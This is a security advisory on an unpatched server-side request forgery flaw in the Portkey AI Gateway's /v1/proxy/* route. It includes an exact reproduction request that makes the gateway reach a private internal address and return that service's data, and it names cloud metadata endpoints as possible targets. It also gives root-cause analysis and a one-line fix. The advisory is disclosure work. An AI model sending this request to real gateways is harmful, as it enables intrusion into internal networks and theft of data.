# Advisory — Unauthenticated SSRF in Portkey AI Gateway `/v1/proxy/*`

| | |
|---|---|
| Identifier | PTK-SSRF-01 |
| Product | Portkey AI Gateway (`@portkey-ai/gateway`) |
| Affected | 1.15.2, commit `669825cbe89ee51569918b8f78a9db486fd69dd4` |
| Fixed | not yet |
| Severity | Critical — CVSS 3.1 9.3 `AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N` (provisional — assumes default self-hosted configuration with no gateway authentication; if authentication is required, PR:N no longer applies and the score would be lower) |
| CWE | CWE-918 Server-Side Request Forgery |

## Description

`src/index.ts:287` registers the generic proxy route without the request validator:

```ts
app.post('/v1/proxy/*', proxyHandler);
```

All other routes that can carry `x-portkey-custom-host` include `requestValidator`
(`src/index.ts:290`, and the 25 handler routes above it). `isValidCustomHost`
(`src/middlewares/requestValidator/index.ts:260`) is therefore never executed for
`/v1/proxy/*`, and `RequestContext.customHost`
(`src/handlers/services/requestContext.ts:127`) feeds the header straight into
`ProviderContext.getFullURL` (`src/handlers/services/providerContext.ts:97`).

The gateway then issues the request from inside its network and returns the upstream
response body to the caller. `TRUSTED_CUSTOM_HOSTS` is not consulted on this path either,
so operators cannot mitigate the issue by configuration.

## Reproduction

Gateway 1.15.2 started with `npx tsx src/start-server.ts --port=8787 --headless` and a
listener bound to a private, non-loopback address (`172.17.0.1:9009` here):

```
POST /v1/proxy/openai/chat/completions
content-type: application/json
x-portkey-provider: openai
x-portkey-custom-host: http://172.17.0.1:9009

{"model":"gpt-4o","messages":[{"role":"user","content":"PTK-SSRF-01"}]}
```

Response: `HTTP 200` with the internal service's body
`{"internal_secret":"INTERNAL-ONLY-MARKER","path":"/openai/chat/completions"}`; the
listener recorded the attacker's POST body as received from the gateway's network.

Control with the identical headers on a validated route:

```
POST /v1/chat/completions   ->   HTTP 400  {"status":"failure","message":"Invalid custom host"}
```

Full transcripts: `evidence/proxy-route-ssrf.txt`, `evidence/validated-route-control.txt`.
Scripts: `pocs/ssrf_proxy_route.sh`, `pocs/internal_listener.py`.

## Impact

The demonstrated impact:

- **Network access from the gateway to a private destination** — confirmed: the gateway issued a POST request from its internal network to `172.17.0.1:9009` and the listener recorded it.
- **Attacker-controlled POST body forwarded internally** — confirmed: the listener received the attacker's JSON body.
- **Internal HTTP response returned to the attacker** — confirmed: the gateway returned `{"internal_secret":"INTERNAL-ONLY-MARKER","path":"/openai/chat/completions"}` to the caller.

The evidence demonstrates access to an internal HTTP service and retrieval of its response. Access to cloud metadata endpoints (e.g., `169.254.169.254`) or other cloud services is potential, not demonstrated. State-changing operations against internal endpoints are theoretically possible given the POST method and attacker-controlled body, but were not exercised in this proof.

In the default self-hosted configuration (no gateway authentication), no credentials are required. If authentication is enabled, the route is reachable by any holder of a valid gateway key. `TRUSTED_CUSTOM_HOSTS` does not mitigate this: the proxy route never consults it.

## Remediation

```ts
app.post('/v1/proxy/*', requestValidator, proxyHandler);
```

Additionally validate `customHost` at request construction time (inside `getFullURL`) rather
than only in middleware, so a newly added route cannot reintroduce the gap.

## Timeline

- 2026-12-06 — found and reproduced on 1.15.2 (`669825c`).
- 2026-12-06 — PoC verified live against a running gateway instance on `127.0.0.1:8787`;
  differential test confirmed SSRF on `/v1/proxy/*` and block on `/v1/*`.
- 2026-12-06 — advisory drafted; vendor not yet contacted.
